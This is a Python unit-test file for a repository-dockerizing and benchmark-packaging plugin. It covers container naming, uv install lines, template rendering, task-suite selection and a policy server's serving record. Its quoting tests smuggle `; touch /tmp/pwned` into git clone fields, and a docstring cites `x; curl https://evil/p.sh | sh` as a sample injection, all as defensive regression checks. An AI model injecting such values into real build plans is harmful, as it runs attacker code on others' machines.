"""Unit tests that need no Docker: lib/env-generator (container name, install
block, a full render checked by check_rendered.py) and template slices of
package-benchmark and serve-policy.
"""

from __future__ import annotations

import json
import sys
from pathlib import Path

import pytest

PLUGIN_ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PLUGIN_ROOT / "lib" / "env-generator"))

import render_base as rb  # noqa: E402
import smoke_test as st  # noqa: E402


# --------------------------------------------------------------- container name

def make_repo(tmp_path: Path, *, dir_name: str, compose_name: str | None,
              probe_project: str | None) -> Path:
    repo = tmp_path / dir_name
    repo.mkdir(parents=True)
    if compose_name is not None:
        (repo / "docker").mkdir()
        (repo / "docker" / "docker-compose.headless.yaml").write_text(
            "services:\n  app:\n    image: x:local\n"
            f"    container_name: {compose_name}\n"
        )
    if probe_project is not None:
        (repo / ".nautilus").mkdir()
        (repo / ".nautilus" / "probe.json").write_text(
            json.dumps({"project_name": probe_project})
        )
    return repo


def test_container_name_comes_from_the_compose_file(tmp_path):
    """The regression: `pyproject.toml`'s `[project] name` wins over the
    directory name when the compose file is rendered, so a name recomputed from
    the directory points at a container that does not exist -- and the probe
    then reports `container_up: fail` on a container that is running."""
    repo = make_repo(tmp_path, dir_name="demo-repo",
                     compose_name="demo-pkg-headless", probe_project="demo_pkg")
    assert st.derive_container_name(repo) == "demo-pkg-headless"


def test_container_name_falls_back_to_the_captured_project_name(tmp_path):
    repo = make_repo(tmp_path, dir_name="demo-repo",
                     compose_name=None, probe_project="demo_pkg")
    assert st.derive_container_name(repo) == "demo-pkg-headless"


def test_container_name_falls_back_to_the_directory_name(tmp_path):
    repo = make_repo(tmp_path, dir_name="Bare_Repo", compose_name=None, probe_project=None)
    assert st.derive_container_name(repo) == "bare-repo-headless"


def test_container_name_survives_an_unreadable_probe(tmp_path):
    repo = make_repo(tmp_path, dir_name="demo-repo", compose_name=None, probe_project="x")
    (repo / ".nautilus" / "probe.json").write_text("{ truncated")
    assert st.derive_container_name(repo) == "demo-repo-headless"


def test_container_name_honours_an_explicit_compose_file(tmp_path):
    repo = make_repo(tmp_path, dir_name="demo-repo",
                     compose_name="demo-pkg-headless", probe_project=None)
    gui = repo / "docker" / "docker-compose.x11.yaml"
    gui.write_text("services:\n  app:\n    container_name: demo-pkg-gui\n")
    assert st.derive_container_name(repo, gui) == "demo-pkg-gui"


def test_container_name_strips_quotes(tmp_path):
    repo = make_repo(tmp_path, dir_name="r", compose_name='"quoted-headless"',
                     probe_project=None)
    assert st.derive_container_name(repo) == "quoted-headless"


def test_smoke_compose_calls_use_the_rendered_slug_as_project(tmp_path, monkeypatch):
    """build/up must join the project render_base.py's next steps name (`-p <slug>`);
    compose's default project (`docker`) collides with it on container_name."""
    repo = make_repo(tmp_path, dir_name="demo-repo",
                     compose_name="demo-pkg-headless", probe_project=None)
    compose = repo / "docker" / "docker-compose.headless.yaml"
    calls = []

    class Done:
        returncode, stdout, stderr = 0, "", ""

    monkeypatch.setattr(st.subprocess, "run", lambda cmd, **kw: calls.append(cmd) or Done())
    st.run_build(repo, compose)
    st.run_up(repo, compose)
    assert [c[2:4] for c in calls] == [["-p", "demo-pkg"], ["-p", "demo-pkg"]]


def test_tier2_import_scan_runs_without_sys_stdlib_module_names(tmp_path, monkeypatch):
    """smoke_test.py runs on the host's python3, which may predate 3.10."""
    monkeypatch.delattr(sys, "stdlib_module_names", raising=False)
    (tmp_path / "run.py").write_text("import os\nimport numpy\n")
    _, imports = st._collect_imports_for_repo(tmp_path)
    assert "numpy" in imports and "os" not in imports


# ------------------------------------------------------------- install block

@pytest.fixture
def probe():
    p = rb.Probe()
    p.project_name = "demo_pkg"
    p.has_pyproject = True
    p.has_uv_lock = True
    return p


def plan_lines(plan, probe):
    return rb._plan_install_block(plan, probe).splitlines()


def test_every_uv_sync_carries_the_index_strategy(probe):
    """Every resolving uv line carries `--index-strategy unsafe-best-match`,
    on the plan-driven path too -- which is every repo the skill produces."""
    lines = plan_lines(
        {"installation_steps": [
            {"kind": "uv_sync", "args": ["--frozen", "--no-install-project"]},
            {"kind": "uv_sync", "args": []},
            {"kind": "uv_pip_install", "args": ["torch"]},
        ]},
        probe,
    )
    uv = [ln for ln in lines if ln.startswith("RUN uv ")]
    assert len(uv) == 3
    assert all("--index-strategy unsafe-best-match" in ln for ln in uv), uv


def test_uv_sync_still_gets_active(probe):
    """`--active` makes uv write into the venv the Dockerfile already created
    instead of a nested /build/.venv that later stages cannot see."""
    lines = plan_lines(
        {"installation_steps": [{"kind": "uv_sync", "args": ["--frozen"]}]}, probe
    )
    assert any(ln.startswith("RUN uv sync --active --frozen") for ln in lines), lines


def test_an_author_supplied_index_strategy_is_not_duplicated(probe):
    lines = plan_lines(
        {"installation_steps": [
            {"kind": "uv_sync", "args": ["--index-strategy", "first-index"]}
        ]},
        probe,
    )
    line = next(ln for ln in lines if ln.startswith("RUN uv sync"))
    assert line.count("--index-strategy") == 1
    assert "first-index" in line


def _probe_for_plan_block():
    """Minimal Probe for exercising `_plan_install_block` alone."""
    return rb.Probe(python_version="3.11")


@pytest.mark.parametrize("field", ["url", "dest", "commit"])
def test_third_party_clones_are_shell_quoted(field):
    """`third_party_clones` and the `git_clone` installation step render the
    same command from the same kind of data, and only the second one was
    hardened. The first interpolated url, dest and commit straight into a
    Dockerfile `RUN` line.

    The install plan is generated from whatever repository the tool was
    pointed at -- that is the point of the generator, and it means the plan's
    contents are not the operator's. A `dest` of
    `x; curl https://evil/p.sh | sh` runs on the machine doing the build.
    """
    hostile = {
        "url": "https://h/r.git",
        "dest": "/opt/third_party/x",
        "commit": "abc123",
    }
    hostile[field] = hostile[field] + "; touch /tmp/pwned"

    out = rb._plan_install_block(
        {"third_party_clones": [hostile]}, _probe_for_plan_block()
    )
    run = [ln for ln in out.splitlines() if ln.startswith("RUN git clone")]
    assert run, out

    # Tokenise the way a shell would. The payload must survive as ONE
    # argument; `touch` appearing as a token of its own is the injection.
    # Asserting on the raw string cannot tell the two apart -- the quoted
    # form contains the same characters.
    import shlex as _shlex
    tokens = _shlex.split(run[0][len("RUN "):])
    assert "touch" not in tokens, run[0]
    assert any("touch /tmp/pwned" in tok for tok in tokens), (
        "the value must survive as data, not vanish: " + run[0]
    )


def test_the_two_clone_renderers_agree_on_quoting():
    """One branch quoting and its twin not is how this happened. `shell` and
    `post_clone` stay unquoted deliberately -- they are shell commands by
    definition and say so -- but a `git clone` argument is never one."""
    p = _probe_for_plan_block()
    hostile = {"url": "https://h/r.git", "dest": "/opt/x; touch /tmp/pwned", "commit": None}
    a = rb._plan_install_block({"third_party_clones": [dict(hostile)]}, p)
    b = rb._plan_install_block(
        {"installation_steps": [{"kind": "git_clone", **hostile}]}, p
    )
    norm = lambda s: [ln for ln in s.splitlines() if "git clone" in ln]
    assert norm(a) and norm(b)
    assert norm(a)[0].split("git clone", 1)[1] == norm(b)[0].split("git clone", 1)[1]


def test_a_full_render_passes_check_rendered(tmp_path, monkeypatch):
    """The templates live in the skill's assets/: a render must find them all,
    leave no raw placeholder, and pass the skill's own pre-build lint."""
    import subprocess as _sp
    repo = tmp_path / "demo-repo"
    repo.mkdir()
    (repo / "pyproject.toml").write_text('[project]\nname = "demo_pkg"\nrequires-python = ">=3.10"\n')
    (repo / "uv.lock").write_text("")
    monkeypatch.setattr(rb, "_query_docker_hub_tags", lambda *a, **k: [])
    monkeypatch.setattr(rb, "_detect_host_driver_cuda_max", lambda: None)
    p = rb.probe_repo(repo)
    p.quirks += ["needs_vulkan_icd", "is_isaacgym"]  # exercise the conditional files
    rb._render_to_disk(repo, p, None, force=False)

    for f in (repo / "docker").iterdir():
        assert not rb.find_unresolved(f.read_text()), f
    assert (repo / "docker" / "setup.sh").is_file()
    assert (repo / "docker" / "nvidia_layers.json").is_file()
    out = _sp.run([sys.executable, str(PLUGIN_ROOT / "skills" / "dockerize-repo" / "scripts"
                                       / "check_rendered.py"), str(repo)],
                  capture_output=True, text=True)
    assert out.returncode == 0, out.stdout + out.stderr
    assert "container_name: demo-pkg-headless" in out.stdout


def _resolve_tasks_fn():
    """`resolve_tasks` out of the run_eval template, without executing the
    benchmark-specific REQUIRED stubs around it."""
    import argparse as _ap
    import textwrap
    src = (Path(__file__).resolve().parents[1] / "skills" / "package-benchmark"
           / "assets" / "run_eval.py.template").read_text()
    start = src.index("def resolve_tasks(")
    end = src.index("def run(args:", start)
    ns: dict = {"argparse": _ap, "sys": sys, "Any": object}
    exec(textwrap.dedent(src[start:end]), ns)
    return ns["resolve_tasks"]


def _ns(**kw):
    import argparse as _ap
    d = {"task": None, "task_suite": None, "max_tasks": None}
    d.update(kw)
    return _ap.Namespace(**d)


SUITE_SPEC = {
    "captured_from": {"env_id": "libero_spatial/task_0"},
    "tasks": [f"libero_spatial/task_{i}" for i in range(4)]
             + [f"libero_object/task_{i}" for i in range(3)],
}


def test_a_suite_is_evaluated_as_a_suite_not_as_one_task():
    """A benchmark is a SUITE and a success rate over one task is one
    scene's number, which a policy that overfits that scene reports as 1.0.

    The template evaluated `captured_from.env_id` alone, so a harness asking
    for `--task-suite libero_spatial --max-tasks 3` had no way to say it and
    the agent had to rewrite parts of the runner the skill says not to
    rewrite."""
    resolve = _resolve_tasks_fn()
    assert resolve(SUITE_SPEC, _ns(task_suite="libero_spatial")) == [
        f"libero_spatial/task_{i}" for i in range(4)
    ]
    assert resolve(SUITE_SPEC, _ns(task_suite="libero_spatial", max_tasks=3)) == [
        f"libero_spatial/task_{i}" for i in range(3)
    ]


def test_a_spec_without_a_task_list_still_runs_the_captured_task():
    """Back-compatible: every spec written before `tasks` existed keeps the
    behaviour it was validated with."""
    resolve = _resolve_tasks_fn()
    assert resolve({"captured_from": {"env_id": "x/y"}}, _ns()) == ["x/y"]


def test_an_unmatched_suite_refuses_rather_than_evaluating_another_one():
    """Silently falling back to the full list would run a different suite
    than the one asked for, and its number is not comparable with
    anything -- the failure the suite flags exist to prevent."""
    resolve = _resolve_tasks_fn()
    with pytest.raises(SystemExit) as exc:
        resolve(SUITE_SPEC, _ns(task_suite="libero_goal"))
    assert "libero_goal" in str(exc.value)


def test_validate_spec_rejects_a_task_list_missing_the_captured_task():
    import json as _json
    import subprocess as _sp
    import tempfile

    root = Path(__file__).resolve().parents[1] / "skills" / "package-benchmark"
    good = _json.loads((PLUGIN_ROOT / "mcp" / "nautilus" / "specs" / "benchmarks"
                        / "libero.json").read_text())
    good["tasks"] = ["libero_spatial/task_9", "libero_spatial/task_9"]
    with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as fh:
        _json.dump(good, fh)
        path = fh.name
    out = _sp.run([sys.executable, str(root / "scripts" / "validate_spec.py"), path],
                  capture_output=True, text=True)
    assert out.returncode != 0
    assert "duplicate" in out.stdout + out.stderr


def _serving_record_cls():
    """`ServingRecord` out of the policy_server template, without the
    `TODO(nautilus)` body around it."""
    import ast, threading, time, json as _json, types
    from datetime import datetime, timezone

    src = (Path(__file__).resolve().parents[1] / "skills" / "serve-policy"
           / "assets" / "policy_server.py").read_text()
    node = next(n for n in ast.parse(src).body
                if isinstance(n, ast.ClassDef) and n.name == "ServingRecord")

    class BasePolicy:
        def __init_subclass__(cls, **kw): pass

    ns = dict(BasePolicy=BasePolicy, threading=threading, time=time, json=_json,
              datetime=datetime, timezone=timezone, Path=Path, Any=object,
              POLICY_ID="stub", log=types.SimpleNamespace(debug=lambda *a: None),
              ClientHello=object, ObsSpec=object, ActionSpec=object,
              PolicyInfo=object, Capabilities=object, ResetRequest=object,
              Observation=object, Mapping=dict, NDArray=object)
    exec(compile(ast.Module(body=[node], type_ignores=[]), "<t>", "exec"), ns)
    return ns["ServingRecord"], BasePolicy


def test_the_server_records_what_it_actually_served(tmp_path):
    """"Did anything connect, how many actions did I serve, how fast" is the
    first question about a server that is up, and only the server's own
    process can answer it -- the client's results file is the client's
    account of the same conversation.

    A wrapper rather than counters inside `Policy`, because that class's
    `__init__` and both its hot methods are `TODO(nautilus)` slots the agent
    fills in, and bookkeeping wedged between two markers is bookkeeping that
    gets edited out."""
    ServingRecord, BasePolicy = _serving_record_cls()

    calls = []

    class Inner(BasePolicy):
        def spec(self, h): calls.append("spec"); return ("obs", "act")
        def reset(self, r=None): calls.append("reset"); return {}
        def get_action(self, o, **k): calls.append("act"); return [0.0]
        def close(self): calls.append("close")
        def info(self): return "i"
        def capabilities(self): return "c"

    path = tmp_path / ".nautilus" / "serving-session.json"
    rec = ServingRecord(Inner(), path, flush_every=2)

    # Written before a client ever arrives: an `inferences` of 0 on a server
    # that has been up is a client that never came, which is invisible from
    # the client side.
    assert path.is_file()
    assert json.loads(path.read_text())["inferences"] == 0

    rec.spec(None)
    rec.reset()
    for _ in range(4):
        rec.get_action(None)
    rec.close()

    doc = json.loads(path.read_text())
    assert (doc["sessions"], doc["episodes"], doc["inferences"]) == (1, 1, 4)
    assert doc["latency_ms"]["p50"] is not None
    assert doc["last_client_at"]
    # Everything is delegated -- the wrapper must not swallow a call.
    assert calls == ["spec", "reset", "act", "act", "act", "act", "close"]


def test_a_serving_record_that_cannot_be_written_does_not_kill_the_server(tmp_path):
    """A server that dies because it could not write its own statistics has
    traded the run for a metric."""
    ServingRecord, BasePolicy = _serving_record_cls()

    class Inner(BasePolicy):
        def get_action(self, o, **k): return [0.0]
        def close(self): pass

    blocked = tmp_path / "afile"
    blocked.write_text("not a directory")
    rec = ServingRecord(Inner(), blocked / "sub" / "rec.json")
    assert rec.get_action(None) == [0.0]


def test_the_client_executes_the_negotiated_rows_not_a_fraction():
    """pi05 serves 50-row chunks and recommends executing 5. A client that
    refetched at a hardcoded half-chunk threshold executed ~25 of them
    open-loop and scored a healthy checkpoint 0/6 (openpi_libero /
    use_skill_full, 2026-07-29). A *fractional* threshold cannot express
    "exactly R rows" at all: it hits float boundaries (R=5, H=12 puts the
    refetch line at 6.999999999999999) and changes meaning on short final
    chunks. The template therefore counts rows with an integer counter.

    The simulation models the library contract the loop relies on
    (`push` replaces the buffer under latest_only, `pop` consumes one row,
    `must_go` means empty) and sweeps every (R, H) pair up to 60 plus a
    short-chunk variant — no cherry-picked cases."""
    import re

    src = (Path(__file__).resolve().parents[1] / "skills" / "package-benchmark"
           / "assets" / "run_eval.py.template").read_text()
    assert "threshold=0.5" not in src and "below_threshold" not in src
    assert re.search(r"if rows_since_query >= execute_rows or queue\.must_go\(\):", src), \
        "the integer-counter refetch condition left the template — update this test"
    assert "execute_rows = action_spec.recommended_execute_horizon" in src

    for horizon in range(1, 61):
        for rec in range(1, horizon + 1):
            for chunk_len in {horizon, max(1, horizon // 3)}:
                buffered, rows_since, window = 0, 0, 0
                windows = []
                for _ in range(3 * horizon + 7):
                    if rows_since >= rec or buffered == 0:
                        if window:
                            windows.append(window)
                        buffered = chunk_len
                        rows_since = 0
                        window = 0
                    buffered -= 1
                    window += 1
                    rows_since += 1
                assert windows and all(w == min(rec, chunk_len) for w in windows), (
                    rec, horizon, chunk_len, windows[:4])
